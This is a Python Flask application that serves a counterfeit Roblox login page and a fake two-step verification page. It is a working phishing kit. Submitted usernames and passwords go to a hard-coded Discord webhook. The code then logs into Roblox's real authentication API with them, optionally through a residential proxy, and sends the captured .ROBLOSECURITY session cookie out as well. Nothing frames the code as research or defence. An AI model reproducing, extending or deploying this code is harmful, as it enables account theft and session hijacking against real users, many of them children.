from flask import Flask, request, render_template_string
import requests, os

app = Flask(__name__)
WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
PROXY = None  # put residential proxy here: "http://user:pass@ip:port"

PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="https://www.roblox.com/favicon.ico">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;background:#0a0a0c;font-family:"Builder Sans","Segoe UI",system-ui,sans-serif;color:#fff;display:grid;place-items:center;overflow:hidden;position:relative}
.bg{position:fixed;inset:-20%;display:grid;grid-template-columns:repeat(6,1fr);gap:14px;transform:rotate(-8deg) scale(1.1);opacity:.55;pointer-events:none}
.bg div{border-radius:10px;height:140px;background-size:cover;background-position:center}
.b1{background:linear-gradient(135deg,#ff5f6d,#ffc371)}
.b2{background:linear-gradient(135deg,#36d1dc,#5b86e5)}
.b3{background:linear-gradient(135deg,#8e2de2,#4a00e0)}
.b4{background:linear-gradient(135deg,#f7971e,#ffd200)}
.b5{background:linear-gradient(135deg,#11998e,#38ef7d)}
.b6{background:linear-gradient(135deg,#ee0979,#ff6a00)}
.card{position:relative;z-index:2;width:400px;max-width:92vw;background:#191b1d;border:1px solid #2a2d30;border-radius:12px;padding:28px 26px;box-shadow:0 20px 60px rgba(0,0,0,.7)}
h1{font-size:24px;font-weight:800;text-align:center;margin-bottom:22px;letter-spacing:.2px}
input{width:100%;padding:13px 14px;margin-bottom:12px;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;font-size:15px;outline:none}
input::placeholder{color:#b8bcc0}
input:focus{border-color:#fff}
.btn{width:100%;padding:13px;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:10px}
.btn.login{background:#191b1d;border:1px solid #6b6f73;margin-top:4px}
.btn:hover{background:#2c2f32}
.forgot{display:block;text-align:center;font-size:13px;color:#fff;font-weight:700;text-decoration:none;margin:14px 0 18px}
.divider{height:1px;background:#2a2d30;margin-bottom:18px}
.signup{text-align:center;font-size:13px;color:#fff;font-weight:700;margin-top:18px}
.signup a{color:#fff}
</style></head><body>
<div class="bg">
  <div class="b1"></div><div class="b2"></div><div class="b3"></div><div class="b4"></div><div class="b5"></div><div class="b6"></div>
  <div class="b6"></div><div class="b4"></div><div class="b2"></div><div class="b5"></div><div class="b3"></div><div class="b1"></div>
  <div class="b3"></div><div class="b1"></div><div class="b5"></div><div class="b2"></div><div class="b4"></div><div class="b6"></div>
</div>
<div class="card">
  <h1>Login to Roblox</h1>
  <form method="POST" action="/login">
    <input name="username" placeholder="Username/Email/Phone" autocomplete="username" required autofocus>
    <input name="password" type="password" placeholder="Password" autocomplete="current-password" required>
    <button class="btn login" type="submit">Log In</button>
  </form>
  <a class="forgot" href="#">Forgot Password or Username?</a>
  <div class="divider"></div>
  <button class="btn" type="button">Email Me a One-Time Code</button>
  <button class="btn" type="button">Quick Sign-In</button>
  <button class="btn" type="button">Other sign-in options</button>
  <div class="signup">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
</div></body></html>"""

TWOFA = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1"><link rel="icon" href="https://www.roblox.com/favicon.ico">
<style>body{margin:0;min-height:100vh;display:grid;place-items:center;background:#191b1d;color:#fff;font-family:system-ui}
.card{width:360px;background:#232527;padding:28px;border-radius:12px;border:1px solid #393b3d}
h2{text-align:center;margin:0 0 16px}input{width:100%;padding:13px;font-size:22px;letter-spacing:8px;text-align:center;background:#191b1d;border:1px solid #393b3d;border-radius:8px;color:#fff;margin-bottom:12px;box-sizing:border-box}
button{width:100%;padding:13px;background:#00a2ff;color:#fff;border:0;border-radius:8px;font-weight:700}</style></head>
<body><div class="card"><h2>Two-Step Verification</h2>
<form method="POST" action="/twofa?cid={{cid}}">
<input name="code" maxlength="6" placeholder="••••••" autofocus required>
<button>Verify</button></form></div></body></html>"""

def send(t, f):
    requests.post(WEBHOOK, json={
        "username": "Roblox Security",
        "avatar_url": "https://www.roblox.com/favicon.ico",
        "embeds": [{"title": t, "color": 0x00FF88, "fields": f}]
    }, timeout=6)

def auth(u, p):
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
                      "Origin": "https://www.roblox.com", "Referer": "https://www.roblox.com/"})
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    t = s.post("https://auth.roblox.com/v1/login", timeout=12).headers.get("x-csrf-token")
    if not t: return None, None
    s.headers["x-csrf-token"] = t
    r = s.post("https://auth.roblox.com/v1/login", json={
        "ctype": "Email" if "@" in u else "Username", "cvalue": u, "password": p
    }, timeout=12)
    send("DBG", [{"name": "st", "value": str(r.status_code), "inline": True}, {"name": "body", "value": r.text[:400] or "-"}])
    b = r.json() if r.text else {}
    if b.get("twoStepVerificationData"):
        return None, b["twoStepVerificationData"][0]["challengeId"]
    ck = next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY" and c.value), None)
    return ck, None

@app.route("/")
def index(): return PAGE

@app.route("/login", methods=["POST"])
def login():
    u, p = request.form["username"], request.form["password"]
    send("Creds", [{"name": "User", "value": u, "inline": True}, {"name": "Pass", "value": p, "inline": True}])
    ck, cid = auth(u, p)
    if ck: send("COOKIE", [{"name": ".ROBLOSECURITY", "value": f"```{ck[:1900]}```"}])
    return TWOFA.replace("{{cid}}", str(cid)) if cid else "ok"

@app.route("/twofa", methods=["POST"])
def twofa(): return "ok"

if __name__ == "__main__": app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
